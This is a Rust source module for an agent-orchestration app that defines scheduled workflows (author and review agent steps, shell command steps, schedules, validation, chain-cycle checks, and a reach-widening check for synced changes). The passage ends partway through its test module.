//! Workflows: a saved prompt run on a project on a schedule by one agent (the
//! author), then reviewed by zero or more review steps on other presets.
//!
//! This module is pure: the persisted definition types, the schedule
//! arithmetic and the validation rules, with no I/O and no clock reads. The app
//! builds a [`LocalClock`] and labels every problem enum returned here.

use serde::{Deserialize, Serialize};
use uuid::Uuid;

use self::verdict::cut_chars;
use crate::{AgentPreset, LoopSchedule, OverrideError, PresetKind, has_verified_startup};

pub mod command;
pub mod ctl;
pub mod prompts;
pub mod reducer;
pub mod run;
pub mod step;
pub mod templates;
pub mod verdict;

/// The shortest interval a workflow may repeat at, in minutes.
pub const MIN_INTERVAL_MINUTES: u32 = 5;
/// The most fix rounds one run may spend.
pub const MAX_FIX_ROUNDS: u8 = 5;
/// The most review steps one workflow may have.
pub const MAX_REVIEW_STEPS: usize = 5;
/// The most Shift+Tab presses a step may send to reach auto mode.
pub const MAX_AUTO_MODE_PRESSES: u8 = 9;
/// How long a step may run before it is given up on, in minutes.
pub const DEFAULT_STEP_TIMEOUT_MINUTES: u32 = 60;
/// The most command steps one workflow may have.
pub const MAX_COMMANDS: usize = 10;
/// The longest command line (or script) a command step may hold, in characters.
pub const MAX_COMMAND_CHARS: usize = 4000;
/// How long a command step may run before it is stopped, in minutes, when none is set.
pub const DEFAULT_COMMAND_TIMEOUT_MINUTES: u32 = 10;
/// The longest time limit a command step may be given, in minutes.
pub const MAX_COMMAND_TIMEOUT_MINUTES: u32 = 120;
/// The most characters of a command's own line a display name takes.
const COMMAND_NAME_MAX_CHARS: usize = 40;

const SECONDS_PER_DAY: u64 = 86_400;

fn default_step_timeout_minutes() -> u32 {
    DEFAULT_STEP_TIMEOUT_MINUTES
}

fn default_command_timeout_minutes() -> u32 {
    DEFAULT_COMMAND_TIMEOUT_MINUTES
}

/// A local wall-clock time of day.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct TimeOfDay {
    /// Hour, 0 to 23.
    #[serde(default)]
    pub hour: u8,
    /// Minute, 0 to 59.
    #[serde(default)]
    pub minute: u8,
}

impl TimeOfDay {
    /// Seconds since local midnight.
    pub fn seconds(self) -> u32 {
        u32::from(self.hour) * 3600 + u32::from(self.minute) * 60
    }

    /// Whether the hour is 0 to 23 and the minute 0 to 59.
    pub fn is_valid(self) -> bool {
        self.hour < 24 && self.minute < 60
    }
}

/// The weekdays a schedule may fire on. Bit 0 is Monday, bit 6 is Sunday. A mask
/// with none of the seven bits set, or all seven, means every day.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(transparent)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct DayMask(pub u8);

impl DayMask {
    /// No day picked, which reads as every day.
    pub const EVERY_DAY: DayMask = DayMask(0);
    /// Monday to Friday.
    pub const WEEKDAYS: DayMask = DayMask(0b0001_1111);

    const ALL_BITS: u8 = 0b0111_1111;

    /// Whether `weekday` (0 = Monday) is allowed. A value over 6 is never
    /// allowed unless the mask is every day.
    pub fn allows(self, weekday: u8) -> bool {
        self.is_every_day() || (weekday <= 6 && self.0 & (1 << weekday) != 0)
    }

    /// Whether none or all of the seven days are set.
    pub fn is_every_day(self) -> bool {
        let days = self.0 & Self::ALL_BITS;
        days == 0 || days == Self::ALL_BITS
    }

    /// This mask with `weekday` (0 = Monday) turned on or off. A value over 6 changes
    /// nothing. Turning off the last day set leaves the mask empty, which reads as
    /// every day.
    pub fn with(self, weekday: u8, on: bool) -> DayMask {
        if weekday > 6 {
            return self;
        }
        let bit = 1 << weekday;
        DayMask(if on { self.0 | bit } else { self.0 & !bit })
    }
}

/// What starts a workflow run.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub enum Trigger {
    /// Only when started by hand.
    #[default]
    Manual,
    /// Every N minutes since the workflow was armed or last fired.
    EveryMinutes {
        #[serde(default)]
        minutes: u32,
    },
    /// Every N hours since the workflow was armed or last fired.
    EveryHours {
        #[serde(default)]
        hours: u32,
    },
    /// Once at each of these local times of day.
    At {
        #[serde(default)]
        times: Vec<TimeOfDay>,
    },
}

/// When a [`Workflow`] fires: a [`Trigger`] on the weekdays a [`DayMask`] allows.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct WorkflowSchedule {
    /// What starts a run.
    #[serde(default)]
    pub trigger: Trigger,
    /// The weekdays a run may start on.
    #[serde(default)]
    pub days: DayMask,
}

/// The local time the app reads for a schedule check. Core never reads a clock.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct LocalClock {
    /// Unix seconds.
    pub now: u64,
    /// Seconds since local midnight.
    pub tod: u32,
    /// Weekday, 0 = Monday.
    pub weekday: u8,
}

impl LocalClock {
    /// The unix second of today's local midnight.
    fn midnight(self) -> u64 {
        self.now.saturating_sub(u64::from(self.tod))
    }
}

/// The agent behind one step of a workflow, and how to launch it.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct StepAgent {
    /// The agent preset to launch. `None` is a step with no agent chosen yet.
    #[serde(default)]
    pub preset_id: Option<Uuid>,
    /// The preset's name when `preset_id` doesn't resolve on this computer, kept so
    /// sync never drops it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub preset_name: Option<String>,
    /// Model to launch with instead of the preset's own.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub model: Option<String>,
    /// Reasoning effort to launch with instead of the preset's own.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub effort: Option<String>,
    /// Shift+Tab presses to send after the agent starts (to reach auto mode).
    #[serde(default)]
    pub auto_mode_presses: u8,
}

/// One review of the author's changes, on its own agent.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct ReviewStep {
    /// Identity that survives edits and reordering.
    #[serde(default = "Uuid::new_v4")]
    pub id: Uuid,
    /// What the step is called.
    #[serde(default)]
    pub name: String,
    /// The agent that reviews.
    #[serde(default)]
    pub agent: StepAgent,
    /// What to ask the reviewer.
    #[serde(default)]
    pub prompt: String,
}

/// What a command step runs before.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub enum CommandSlot {
    /// The author: once, after the run's folder is ready, and not again in a fix
    /// round.
    #[default]
    Author,
    /// The review step with this id: every time that review is about to start,
    /// so again when it runs again after a fix round.
    Review {
        #[serde(default)]
        id: Uuid,
    },
    /// The end of the run: once, after every review has passed (or, with no
    /// review steps, once the author is found to have changed something), before
    /// anything is published. Never when the run ends with no changes, or with
    /// changes still requested.
    End,
}

/// A shell command line, or a few lines of script, that a run executes without a
/// terminal in the folder it works in, and whose output goes to the next item of
/// the pipeline (see [`Workflow::pipeline`]).
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct CommandStep {
    /// Identity that survives edits and reordering, and that a sync or a team
    /// copy compares by.
    #[serde(default = "Uuid::new_v4")]
    pub id: Uuid,
    /// What the step is called. May be empty: see [`CommandStep::display_name`].
    #[serde(default)]
    pub name: String,
    /// What to run.
    #[serde(default)]
    pub command: String,
    /// What it runs before.
    #[serde(default)]
    pub before: CommandSlot,
    /// Minutes it may run before it is stopped.
    #[serde(default = "default_command_timeout_minutes")]
    pub timeout_minutes: u32,
    /// End the run, as failed, when the command fails. Otherwise the run carries
    /// on, and the next item is told how the command ended.
    #[serde(default)]
    pub stop_on_failure: bool,
}

impl CommandStep {
    /// What to call the step: its name, or, when it has none, the first line of
    /// its command that has anything on it, cut to a short length. Empty when it
    /// has neither.
    pub fn display_name(&self) -> String {
        let name = self.name.trim();
        if !name.is_empty() {
            return name.to_string();
        }
        let line = self
            .command
            .lines()
            .map(str::trim)
            .find(|line| !line.is_empty())
            .unwrap_or_default();
        cut_chars(line, COMMAND_NAME_MAX_CHARS)
    }
}

/// One item of a workflow's pipeline, in the order a run does them.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PipelineItem {
    /// The command step at this index of [`Workflow::commands`].
    Command(usize),
    /// The author.
    Author,
    /// The review step at this index of [`Workflow::reviews`].
    Review(usize),
}

/// The command whose output `item` is given: the command right before it in
/// `pipeline`, if the item before it is one. Only that one command feeds an item;
/// the first item, and one that follows an agent step, are fed nothing.
pub fn command_feeding(pipeline: &[PipelineItem], item: PipelineItem) -> Option<usize> {
    let at = pipeline.iter().position(|other| *other == item)?;
    match pipeline.get(at.checked_sub(1)?) {
        Some(PipelineItem::Command(command)) => Some(*command),
        _ => None,
    }
}

/// Where a workflow run works.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub enum Isolation {
    /// In a new git worktree per run.
    #[default]
    Worktree,
    /// In the project folder itself.
    InPlace,
}

/// What happens when every review passes.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub enum OnPass {
    /// Leave the changes where they are.
    #[default]
    Nothing,
    /// Commit, push and open a draft pull request.
    DraftPr,
}

/// Which outcome of another workflow starts this one.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub enum ChainWhen {
    /// The other run finished without failing or being interrupted.
    #[default]
    Finished,
    /// The other run passed review.
    Passed,
}

/// Start a workflow when another one's run ends.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct ChainTrigger {
    /// The workflow to follow.
    #[serde(default)]
    pub workflow_id: Uuid,
    /// Which outcome of that workflow starts this one.
    #[serde(default)]
    pub when: ChainWhen,
}

/// A saved run: an author prompt on a project, on a schedule, then review steps.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[cfg_attr(feature = "ts", derive(ts_rs::TS))]
pub struct Workflow {
    /// Identity that chain links and run records point at.
    #[serde(default = "Uuid::new_v4")]
    pub id: Uuid,
    /// What the workflow is called.
    #[serde(default)]
    pub name: String,
    /// The project to work on. Nil until one is chosen.
    #[serde(default)]
    pub project_id: Uuid,
    /// The project's portable key (its git remote, or its name) when
    /// `project_id` doesn't resolve on this computer, kept so sync never drops it.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub project_key: Option<String>,
    /// The project's name when it was chosen, for display when it can't be found.
    #[serde(default)]
    pub project_name: String,
    /// What to ask the author.
    #[serde(default)]
    pub prompt: String,
    /// The agent that makes the changes.
    #[serde(default)]
    pub author: StepAgent,
    /// The review steps, run in order.
    #[serde(default)]
    pub reviews: Vec<ReviewStep>,
    /// The command steps. Each says what it runs before; see [`Workflow::pipeline`]
    /// for the order they run in.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub commands: Vec<CommandStep>,
    /// How many times one run may send the author back to fix what a review found.
    #[serde(default)]
    pub max_fix_rounds: u8,
    /// Where each run works.
    #[serde(default)]
    pub isolation: Isolation,
    /// When the workflow fires on its own.
    #[serde(default)]
    pub schedule: WorkflowSchedule,
    /// Only run when the project has changed since the last run.
    #[serde(default)]
    pub only_when_changed: bool,
    /// The most runs in a day. 0 = no limit.
    #[serde(default)]
    pub max_runs_per_day: u32,
    /// Minutes a step may take before the run stops waiting for it.
    #[serde(default = "default_step_timeout_minutes")]
    pub step_timeout_minutes: u32,
    /// What to do when every review passes.
    #[serde(default)]
    pub on_pass: OnPass,
    /// File a task when a run ends with changes still requested.
    #[serde(default)]
    pub task_on_changes: bool,
    /// Start this workflow when another one's run ends.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub after: Option<ChainTrigger>,
    /// Leave the run's panes open once it ends.
    #[serde(default)]
    pub keep_panes: bool,
    /// Whether the schedule is on. Per computer: never synced.
    #[serde(default)]
    pub enabled: bool,
}

impl Workflow {
    /// A workflow with every setting at its default, switched off.
    pub fn new(name: impl Into<String>, project_id: Uuid) -> Self {
        Self {
            id: Uuid::new_v4(),
            name: name.into(),
            project_id,
            project_key: None,
            project_name: String::new(),
            prompt: String::new(),
            author: StepAgent::default(),
            reviews: Vec::new(),
            commands: Vec::new(),
            max_fix_rounds: 0,
            isolation: Isolation::default(),
            schedule: WorkflowSchedule::default(),
            only_when_changed: false,
            max_runs_per_day: 0,
            step_timeout_minutes: DEFAULT_STEP_TIMEOUT_MINUTES,
            on_pass: OnPass::default(),
            task_on_changes: false,
            after: None,
            keep_panes: false,
            enabled: false,
        }
    }

    /// The author, then the review steps in order, with the agent of each.
    pub fn steps(&self) -> impl Iterator<Item = (StepRef, &StepAgent)> {
        std::iter::once((StepRef::Author, &self.author)).chain(
            self.reviews
                .iter()
                .enumerate()
                .map(|(index, review)| (StepRef::Review(index), &review.agent)),
        )
    }

    /// What a run does, in order: the commands that run before the author in list
    /// order, the author, then for each review step in order the commands that run
    /// before it and the review, then the commands at the end. A command whose slot
    /// names a review this workflow does not have is in none of those places
    /// ([`WorkflowProblem::CommandNoReview`] stops such a workflow from running),
    /// and when two reviews share an id the first holds the commands of that id.
    ///
    /// The output of a command goes to the item right after it (see
    /// [`command_feeding`]).
    pub fn pipeline(&self) -> Vec<PipelineItem> {
        let before = |slot: CommandSlot| {
            self.commands
                .iter()
                .enumerate()
                .filter(move |(_, command)| command.before == slot)
                .map(|(index, _)| PipelineItem::Command(index))
        };
        let mut items: Vec<PipelineItem> = before(CommandSlot::Author).collect();
        items.push(PipelineItem::Author);
        for (index, review) in self.reviews.iter().enumerate() {
            let first_with_id = self.reviews.iter().position(|other| other.id == review.id);
            if first_with_id == Some(index) {
                items.extend(before(CommandSlot::Review { id: review.id }));
            }
            items.push(PipelineItem::Review(index));
        }
        items.extend(before(CommandSlot::End));
        items
    }

    /// A copy called `name`, switched off. Its reviews are steps of their own, and
    /// its commands run before those.
    pub fn copy(&self, name: String) -> Self {
        let mut copy = Self {
            id: Uuid::new_v4(),
            name,
            enabled: false,
            ..self.clone()
        };
        let renamed: Vec<(Uuid, Uuid)> = copy
            .reviews
            .iter_mut()
            .map(|review| (std::mem::replace(&mut review.id, Uuid::new_v4()), review.id))
            .collect();
        for command in &mut copy.commands {
            if let CommandSlot::Review { id } = &mut command.before
                && let Some((_, new)) = renamed.iter().find(|(old, _)| old == id)
            {
                *id = *new;
            }
        }
        copy
    }

    /// Every problem that stops this workflow from running, in a stable order:
    /// the order of [`WorkflowProblem`], steps in pipeline order and command steps
    /// in list order, the problems of one command in the order of the enum. Empty
    /// when it is fine. `all` is the saved list. This workflow may be an unsaved draft:
    /// its own chain link is read from `self`, never from its entry in `all`.
    pub fn validate(&self, presets: &[AgentPreset], all: &[Workflow]) -> Vec<WorkflowProblem> {
        let mut problems = Vec::new();
        if self.name.trim().is_empty() {
            problems.push(WorkflowProblem::NoName);
        }
        if self.project_id.is_nil() {
            problems.push(WorkflowProblem::NoProject);
        }
        if self.prompt.trim().is_empty() {
            problems.push(WorkflowProblem::NoPrompt);
        }
        for (index, review) in self.reviews.iter().enumerate() {
            if review.prompt.trim().is_empty() {
                problems.push(WorkflowProblem::ReviewNoPrompt(index));
            }
        }
        if self.reviews.len() > MAX_REVIEW_STEPS {
            problems.push(WorkflowProblem::TooManyReviews);
        }
        for (step, agent) in self.steps() {
            match step_preset(agent, presets) {
                Err(problem) => problems.push(WorkflowProblem::Preset { step, problem }),
                Ok(preset) => {
                    if let Err(error) = preset
                        .with_launch_overrides(agent.model.as_deref(), agent.effort.as_deref())
                    {
                        problems.push(WorkflowProblem::Override { step, error });
                    }
                }
            }
            if agent.auto_mode_presses > MAX_AUTO_MODE_PRESSES {
                problems.push(WorkflowProblem::TooManyPresses(step));
            }
        }
        if self.max_fix_rounds > MAX_FIX_ROUNDS {
            problems.push(WorkflowProblem::TooManyFixRounds);
        }
        match &self.schedule.trigger {
            Trigger::Manual => {}
            Trigger::EveryMinutes { minutes } => {
                if *minutes < MIN_INTERVAL_MINUTES {
                    problems.push(WorkflowProblem::IntervalTooShort);
                }
            }
            Trigger::EveryHours { hours } => {
                if u64::from(*hours) * 60 < u64::from(MIN_INTERVAL_MINUTES) {
                    problems.push(WorkflowProblem::IntervalTooShort);
                }
            }
            Trigger::At { times } => {
                if times.is_empty() {
                    problems.push(WorkflowProblem::NoTimes);
                }
                if times.iter().any(|time| !time.is_valid()) {
                    problems.push(WorkflowProblem::BadTime);
                }
            }
        }
        if let Some(after) = &self.after {
            if after.workflow_id == self.id {
                problems.push(WorkflowProblem::ChainSelf);
            } else if !all.iter().any(|workflow| workflow.id == after.workflow_id) {
                problems.push(WorkflowProblem::ChainMissing);
            } else if chain_reaches(all, after.workflow_id, self.id) {
                problems.push(WorkflowProblem::ChainCycle);
            }
        }
        if self.on_pass == OnPass::DraftPr {
            if self.isolation == Isolation::InPlace {
                problems.push(WorkflowProblem::DraftPrNeedsWorktree);
            }
            if self.reviews.is_empty() {
                problems.push(WorkflowProblem::DraftPrNeedsReview);
            }
        }
        if self.commands.len() > MAX_COMMANDS {
            problems.push(WorkflowProblem::TooManyCommands);
        }
        for (index, command) in self.commands.iter().enumerate() {
            if command.command.trim().is_empty() {
                problems.push(WorkflowProblem::CommandBlank(index));
            } else if command.command.chars().count() > MAX_COMMAND_CHARS {
                problems.push(WorkflowProblem::CommandTooLong(index));
            }
            if !(1..=MAX_COMMAND_TIMEOUT_MINUTES).contains(&command.timeout_minutes) {
                problems.push(WorkflowProblem::CommandTimeout(index));
            }
            if let CommandSlot::Review { id } = command.before
                && !self.reviews.iter().any(|review| review.id == id)
            {
                problems.push(WorkflowProblem::CommandNoReview(index));
            }
        }
        problems
    }
}

/// A step of a workflow's pipeline.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum StepRef {
    /// The author.
    Author,
    /// The review step at this index.
    Review(usize),
}

impl WorkflowSchedule {
    /// Whether the workflow is due now. `anchor` is the unix second it was armed
    /// or last fired: `None` is never due, as is a manual trigger, a day the mask
    /// doesn't allow and an interval of 0. An interval is due once it has
    /// elapsed since the anchor. A list of times is due when the latest valid
    /// time at or before the clock's has not fired since the anchor, so several
    /// missed times fire once. The day boundary is taken from the clock, so a
    /// daylight saving change can shift a slot by up to an hour.
    pub fn is_due(&self, anchor: Option<u64>, clock: LocalClock) -> bool {
        let Some(anchor) = anchor else {
            return false;
        };
        if !self.days.allows(clock.weekday) {
            return false;
        }
        match &self.trigger {
            Trigger::Manual => false,
            Trigger::EveryMinutes { .. } | Trigger::EveryHours { .. } => self
                .interval_seconds()
                .is_some_and(|interval| clock.now.saturating_sub(anchor) >= interval),
            Trigger::At { times } => latest_slot(times, clock.tod)
                .is_some_and(|slot| anchor < clock.midnight() + u64::from(slot.seconds())),
        }
    }

    /// The earliest unix second at or after the clock's at which the workflow is
    /// due, for display and for sleeping until. `None` when it never will be: a
    /// manual trigger, no anchor, a zero interval or no valid time. `Some(clock.now)`
    /// when it is due now.
    pub fn next_fire(&self, anchor: Option<u64>, clock: LocalClock) -> Option<u64> {
        let anchor = anchor?;
        match &self.trigger {
            Trigger::Manual => None,
            Trigger::EveryMinutes { .. } | Trigger::EveryHours { .. } => {
                let interval = self.interval_seconds()?;
                if self.is_due(Some(anchor), clock) {
                    return Some(clock.now);
                }
                // Not due yet, or elapsed on a day the mask doesn't allow.
                let at = anchor.saturating_add(interval).max(clock.now);
                let day = (at - clock.midnight()) / SECONDS_PER_DAY;
                if self.days.allows(weekday_after(clock.weekday, day)) {
                    return Some(at);
                }
                (day + 1..=day + 7)
                    .find(|later| self.days.allows(weekday_after(clock.weekday, *later)))
                    .map(|later| clock.midnight() + later * SECONDS_PER_DAY)
            }
            Trigger::At { times } => {
                let mut slots: Vec<u32> = times
                    .iter()
                    .filter(|time| time.is_valid())
                    .map(|time| time.seconds())
                    .collect();
                if slots.is_empty() {
                    return None;
                }
                if self.is_due(Some(anchor), clock) {
                    return Some(clock.now);
                }
                slots.sort_unstable();
                (0..=7u64)
                    .filter(|day| self.days.allows(weekday_after(clock.weekday, *day)))
                    .flat_map(|day| {
                        let midnight = clock.midnight() + day * SECONDS_PER_DAY;
                        slots.iter().map(move |slot| midnight + u64::from(*slot))
                    })
                    .find(|at| *at > clock.now && *at > anchor)
            }
        }
    }

    /// The interval in seconds, or `None` for no interval or one of 0.
    fn interval_seconds(&self) -> Option<u64> {
        let seconds = match self.trigger {
            Trigger::EveryMinutes { minutes } => u64::from(minutes) * 60,
            Trigger::EveryHours { hours } => u64::from(hours) * 3600,
            Trigger::Manual | Trigger::At { .. } => return None,
        };
        (seconds > 0).then_some(seconds)
    }
}

/// The weekday `days` after one that is `weekday` (0 = Monday).
fn weekday_after(weekday: u8, days: u64) -> u8 {
    ((u64::from(weekday) + days) % 7) as u8
}

/// The latest valid time of day at or before `tod` (seconds since midnight).
fn latest_slot(times: &[TimeOfDay], tod: u32) -> Option<TimeOfDay> {
    times
        .iter()
        .copied()
        .filter(|time| time.is_valid() && time.seconds() <= tod)
        .max()
}

impl From<LoopSchedule> for WorkflowSchedule {
    fn from(schedule: LoopSchedule) -> Self {
        let trigger = match schedule {
            LoopSchedule::EveryMinutes { minutes } => Trigger::EveryMinutes { minutes },
            LoopSchedule::EveryHours { hours } => Trigger::EveryHours { hours },
            LoopSchedule::DailyAt { hour, minute } => Trigger::At {
                times: vec![TimeOfDay { hour, minute }],
            },
        };
        WorkflowSchedule {
            trigger,
            days: DayMask::EVERY_DAY,
        }
    }
}

/// Why a step's preset can't run a workflow.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PresetProblem {
    /// No preset chosen.
    Unset,
    /// The chosen preset isn't on this computer.
    Missing,
    /// The preset opens a browser, not a terminal.
    NotTerminal,
    /// The preset runs the default shell.
    NoProgram,
    /// The preset's program isn't an agent with a verified prompt-delivery protocol.
    Unverified,
}

/// Something that stops a workflow from running or being saved.
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum WorkflowProblem {
    NoName,
    NoProject,
    NoPrompt,
    /// The review step at this index has no prompt.
    ReviewNoPrompt(usize),
    TooManyReviews,
    Preset {
        step: StepRef,
        problem: PresetProblem,
    },
    /// The step's model or effort can't be passed to its preset.
    Override {
        step: StepRef,
        error: OverrideError,
    },
    TooManyPresses(StepRef),
    TooManyFixRounds,
    /// A list of times with no time in it.
    NoTimes,
    /// A time that isn't a time of day.
    BadTime,
    IntervalTooShort,
    /// Chained after itself.
    ChainSelf,
    /// Chained after a workflow that doesn't exist.
    ChainMissing,
    /// Chained after a workflow that is, through its own chain, chained after this one.
    ChainCycle,
    DraftPrNeedsWorktree,
    DraftPrNeedsReview,
    TooManyCommands,
    /// The command step at this index has nothing to run.
    CommandBlank(usize),
    /// The command step at this index is longer than [`MAX_COMMAND_CHARS`].
    CommandTooLong(usize),
    /// The command step at this index has a time limit outside
    /// 1 to [`MAX_COMMAND_TIMEOUT_MINUTES`] minutes.
    CommandTimeout(usize),
    /// The command step at this index runs before a review step this workflow
    /// does not have.
    CommandNoReview(usize),
}

/// The preset a step runs on, or why it can't be used.
pub fn step_preset<'a>(
    agent: &StepAgent,
    presets: &'a [AgentPreset],
) -> Result<&'a AgentPreset, PresetProblem> {
    let id = agent.preset_id.ok_or(PresetProblem::Unset)?;
    let preset = presets
        .iter()
        .find(|preset| preset.id == id)
        .ok_or(PresetProblem::Missing)?;
    if preset.kind != PresetKind::Terminal {
        return Err(PresetProblem::NotTerminal);
    }
    if preset.program.is_none() {
        return Err(PresetProblem::NoProgram);
    }
    if !has_verified_startup(preset.program.as_deref()) {
        return Err(PresetProblem::Unverified);
    }
    Ok(preset)
}

/// Whether following `after` links from workflow `id` leads back to it. A link to
/// a workflow that isn't in `all` ends the walk. Always terminates, even when the
/// chain loops somewhere that doesn't include `id`.
pub fn chain_cycle(all: &[Workflow], id: Uuid) -> bool {
    all.iter()
        .find(|workflow| workflow.id == id)
        .and_then(|workflow| workflow.after.as_ref())
        .is_some_and(|after| chain_reaches(all, after.workflow_id, id))
}

/// Whether the workflow `start`, or one it is chained after through the links
/// in `all`, is `target`. `target`'s own link is never read, so a caller can ask
/// about a link that isn't saved yet. A link to a workflow that isn't in `all`
/// ends the walk, as does coming back to one already visited.
fn chain_reaches(all: &[Workflow], start: Uuid, target: Uuid) -> bool {
    let mut seen = Vec::new();
    let mut current = start;
    loop {
        if current == target {
            return true;
        }
        if seen.contains(&current) {
            return false;
        }
        seen.push(current);
        let Some(next) = all
            .iter()
            .find(|workflow| workflow.id == current)
            .and_then(|workflow| workflow.after.as_ref())
            .map(|after| after.workflow_id)
        else {
            return false;
        };
        current = next;
    }
}

/// Whether `new` could do something on this computer that `old` could not, so a
/// workflow that arrives changed from elsewhere must be switched off until its
/// owner has looked at it again. True when the project differs, the isolation
/// became [`Isolation::InPlace`], `on_pass` became [`OnPass::DraftPr`],
/// `task_on_changes` became true, some command step of `new` is new or has
/// command text or a slot that the step of `old` with the same id does not (a
/// command is what the computer will run, and where), or some step of `new` (the
/// author or any review) has a `(preset_id, auto_mode_presses)` pair that no step
/// of `old` had. Prompts, names, the schedule, the limits, model, effort, fix
/// rounds, `keep_panes`, the chain trigger, and a command step being removed or
/// changing its name, time limit or `stop_on_failure` never count.
pub fn widens_reach(old: &Workflow, new: &Workflow) -> bool {
    if new.project_id != old.project_id
        || (new.isolation == Isolation::InPlace && old.isolation != Isolation::InPlace)
        || (new.on_pass == OnPass::DraftPr && old.on_pass != OnPass::DraftPr)
        || (new.task_on_changes && !old.task_on_changes)
    {
        return true;
    }
    let seen_before = |command: &CommandStep| {
        old.commands.iter().any(|earlier| {
            earlier.id == command.id
                && earlier.command == command.command
                && earlier.before == command.before
        })
    };
    if !new.commands.iter().all(seen_before) {
        return true;
    }
    let known: Vec<(Option<Uuid>, u8)> = old
        .steps()
        .map(|(_, agent)| (agent.preset_id, agent.auto_mode_presses))
        .collect();
    new.steps()
        .any(|(_, agent)| !known.contains(&(agent.preset_id, agent.auto_mode_presses)))
}

#[cfg(test)]
mod tests {
    use super::{
        COMMAND_NAME_MAX_CHARS, ChainTrigger, ChainWhen, CommandSlot, CommandStep,
        DEFAULT_COMMAND_TIMEOUT_MINUTES, DEFAULT_STEP_TIMEOUT_MINUTES, DayMask, Isolation,
        LocalClock, MAX_AUTO_MODE_PRESSES, MAX_COMMAND_CHARS, MAX_COMMAND_TIMEOUT_MINUTES,
        MAX_COMMANDS, MAX_FIX_ROUNDS, MAX_REVIEW_STEPS, MIN_INTERVAL_MINUTES, OnPass, PipelineItem,
        PresetProblem, ReviewStep, SECONDS_PER_DAY, StepAgent, StepRef, TimeOfDay, Trigger,
        Workflow, WorkflowProblem, WorkflowSchedule, chain_cycle, command_feeding, step_preset,
        widens_reach,
    };
    use crate::{AgentPreset, LaunchParam, LoopSchedule, OverrideError, Settings};
    use uuid::Uuid;

    /// Local midnight at the start of a Friday (day 20,000 of the Unix epoch).
    const FRIDAY: u64 = 20_000 * SECONDS_PER_DAY;
    const FRIDAY_WEEKDAY: u64 = 4;

    /// The clock `day` days after that Friday at `hour:minute`.
    fn clock(day: u64, hour: u32, minute: u32) -> LocalClock {
        clock_at(FRIDAY + day * SECONDS_PER_DAY + u64::from(hour * 3600 + minute * 60))
    }

    /// The clock at a unix second at or after that Friday's midnight.
    fn clock_at(now: u64) -> LocalClock {
        let since = now - FRIDAY;
        LocalClock {
            now,
            tod: (since % SECONDS_PER_DAY) as u32,
            weekday: ((FRIDAY_WEEKDAY + since / SECONDS_PER_DAY) % 7) as u8,
        }
    }

    /// The unix second `day` days after that Friday at `hour:minute`.
    fn unix(day: u64, hour: u32, minute: u32) -> u64 {
        clock(day, hour, minute).now
    }

    fn time(hour: u8, minute: u8) -> TimeOfDay {
        TimeOfDay { hour, minute }
    }

    fn at(times: &[(u8, u8)]) -> WorkflowSchedule {
        WorkflowSchedule {
            trigger: Trigger::At {
                times: times.iter().map(|(h, m)| time(*h, *m)).collect(),
            },
            days: DayMask::EVERY_DAY,
        }
    }

    fn every_minutes(minutes: u32) -> WorkflowSchedule {
        WorkflowSchedule {
            trigger: Trigger::EveryMinutes { minutes },
            days: DayMask::EVERY_DAY,
        }
    }

    fn every_hours(hours: u32) -> WorkflowSchedule {
        WorkflowSchedule {
            trigger: Trigger::EveryHours { hours },
            days: DayMask::EVERY_DAY,
        }
    }

    /// `next_fire` is `expected`, which is a real turning point: not due one
    /// second before it, due at it.
    fn assert_fires_at(
        schedule: &WorkflowSchedule,
        anchor: Option<u64>,
        now: LocalClock,
        expected: u64,
    ) {
        assert!(expected > now.now);
        assert_eq!(schedule.next_fire(anchor, now), Some(expected));
        assert!(!schedule.is_due(anchor, clock_at(expected - 1)));
        assert!(schedule.is_due(anchor, clock_at(expected)));
    }

    // --- DayMask ---

    #[test]
    fn day_mask_allows_the_days_it_sets() {
        let mask = DayMask(0b0000_0101);
        assert!(mask.allows(0) && mask.allows(2));
        assert!(!mask.allows(1) && !mask.allows(3) && !mask.allows(6));
        assert!(!mask.allows(7) && !mask.allows(255));
        assert!(!mask.is_every_day());
    }

    #[test]
    fn day_mask_none_or_all_means_every_day() {
        for mask in [
